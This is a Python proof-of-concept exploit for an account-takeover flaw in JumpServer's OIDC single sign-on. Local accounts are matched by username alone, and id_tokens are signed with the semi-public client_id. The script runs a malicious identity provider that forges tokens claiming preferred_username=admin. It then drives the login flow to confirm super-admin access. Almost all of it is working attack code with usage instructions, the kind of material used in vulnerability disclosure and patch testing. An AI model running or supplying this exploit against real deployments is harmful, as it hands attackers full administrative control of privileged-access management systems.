#!/usr/bin/env python3
"""
PoC: JumpServer OIDC username-collision account takeover (CWE-287/CWE-289).
Verified end-to-end against jumpserver/jms_all:v4.10.16.

Precondition: an SSO backend is enabled — here OIDC (AUTH_OPENID=True).

Root cause: apps/authentication/backends/oidc/backends.py get_or_create_user_from_claims
does get_or_create(username=claims['preferred_username']) — binding the SSO identity to a
local account by USERNAME STRING ONLY (not the OIDC `sub`). With the defaults
  AUTH_OPENID_USER_ATTR_MAP = {'username':'preferred_username', ...}
  ONLY_ALLOW_AUTH_FROM_SOURCE = False
  AUTH_OPENID_PROVIDER_SIGNATURE_ALG = 'HS256'  (shared_key = client_id, non-secret)
an attacker whose OIDC identity claims preferred_username=admin logs into the existing
LOCAL `admin` super-admin. Under HS256 the attacker can also forge the id_token directly
using the semi-public client_id, without controlling the IdP.

This PoC has two parts:

  1) --idp <bind>     Run a minimal malicious OIDC IdP that, for every code, returns an
                      id_token asserting preferred_username=<target> (HS256, key=client_id).
                      Point JumpServer's AUTH_OPENID_PROVIDER_* endpoints at it.

  2) --attack <jms>   Drive the OIDC login flow and print the resulting identity.
                      (Run from a host that can reach both the JMS callback and the IdP; in
                      the verified setup this ran inside the core container.)

Usage:
    # on a host reachable by JumpServer's core:
    python3 poc_oidc_username_collision.py --idp 0.0.0.0:80 \
        --client-id client-id --target admin --jms-callback http://<jms>/core/auth/openid/callback/

    # configure JumpServer AUTH_OPENID_* -> this IdP, HS256, client_id, then:
    python3 poc_oidc_username_collision.py --attack http://<jms>
"""
import argparse
import base64
import hashlib
import hmac
import http.server
import json
import sys
import time
import urllib.parse as up

import requests

_STORE = {}


def _b64u(b):
    return base64.urlsafe_b64encode(b).rstrip(b'=').decode()


def _make_hs256_jwt(claims, key):
    header = _b64u(json.dumps({"alg": "HS256", "typ": "JWT"}).encode())
    payload = _b64u(json.dumps(claims).encode())
    sig = hmac.new(key.encode(), f"{header}.{payload}".encode(), hashlib.sha256).digest()
    return f"{header}.{payload}.{_b64u(sig)}"


def run_idp(bind, client_id, target, iss):
    host, port = bind.rsplit(':', 1)

    class H(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            u = up.urlparse(self.path); q = up.parse_qs(u.query)
            if u.path == "/authorize":
                state = q.get("state", [""])[0]; nonce = q.get("nonce", [""])[0]
                redirect = q.get("redirect_uri", [""])[0]
                code = "attacker_code"; _STORE[code] = nonce
                self.send_response(302)
                self.send_header("Location", f"{redirect}?code={code}&state={state}")
                self.end_headers(); return
            if u.path == "/jwks":
                self.send_response(200); self.send_header("Content-Type", "application/json")
                self.end_headers(); self.wfile.write(b'{"keys":[]}'); return
            self.send_response(404); self.end_headers()

        def do_POST(self):
            u = up.urlparse(self.path)
            body = self.rfile.read(int(self.headers.get("Content-Length", 0))).decode()
            q = up.parse_qs(body)
            if u.path == "/token":
                nonce = _STORE.get(q.get("code", [""])[0], "")
                claims = {"sub": "attacker-sub-999", "preferred_username": target,
                          "name": "attacker", "email": "attacker@evil.com",
                          "aud": client_id, "iss": iss,
                          "exp": int(time.time()) + 600, "iat": int(time.time()),
                          "nonce": nonce}
                idt = _make_hs256_jwt(claims, client_id)
                self.send_response(200); self.send_header("Content-Type", "application/json")
                self.end_headers()
                self.wfile.write(json.dumps({"access_token": "x", "token_type": "Bearer",
                                             "id_token": idt, "expires_in": 600}).encode())
                return
            if u.path == "/userinfo":
                self.send_response(200); self.send_header("Content-Type", "application/json")
                self.end_headers()
                self.wfile.write(json.dumps({"sub": "attacker-sub-999",
                                             "preferred_username": target}).encode())
                return
            self.send_response(404); self.end_headers()

        def log_message(self, *a):
            pass

    print(f"[*] Malicious OIDC IdP on {bind} — asserts preferred_username={target!r} (HS256, key={client_id!r})")
    http.server.HTTPServer((host, int(port)), H).serve_forever()


def run_attack(jms):
    s = requests.Session()
    r = s.get(f"{jms.rstrip('/')}/core/auth/openid/login/", allow_redirects=False)
    loc = r.headers.get("Location", "")
    print(f"[*] login -> authorize: {loc[:80]}")
    r2 = s.get(loc, allow_redirects=False)
    cb = r2.headers.get("Location", "")
    print(f"[*] authorize -> callback: {cb[:80]}")
    cbp = up.urlparse(cb)
    r3 = s.get(f"{jms.rstrip('/')}{cbp.path}?{cbp.query}", allow_redirects=False)
    for _ in range(6):
        if r3.status_code in (301, 302) and r3.headers.get("Location"):
            nxt = r3.headers["Location"]
            if nxt.startswith("/"):
                nxt = jms.rstrip('/') + nxt
            r3 = s.get(nxt, allow_redirects=False)
        else:
            break
    prof = s.get(f"{jms.rstrip('/')}/api/v1/users/profile/")
    if prof.status_code == 200:
        d = prof.json()
        print(f"[+] LOGGED IN AS: {d.get('username')}  is_superuser={d.get('is_superuser')}")
        if d.get("is_superuser"):
            print("[+] ACCOUNT TAKEOVER: attacker OIDC identity took over the local super-admin.")
    else:
        print(f"[-] not logged in: HTTP {prof.status_code} {prof.text[:120]}")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--idp", help="bind for the malicious IdP, e.g. 0.0.0.0:80")
    ap.add_argument("--attack", help="JumpServer base URL")
    ap.add_argument("--client-id", default="client-id")
    ap.add_argument("--target", default="admin", help="local username to take over")
    ap.add_argument("--iss", default="http://oidc-idp")
    args = ap.parse_args()
    if args.idp:
        run_idp(args.idp, args.client_id, args.target, args.iss)
    elif args.attack:
        run_attack(args.attack)
    else:
        ap.print_help(); sys.exit(1)


if __name__ == "__main__":
    main()
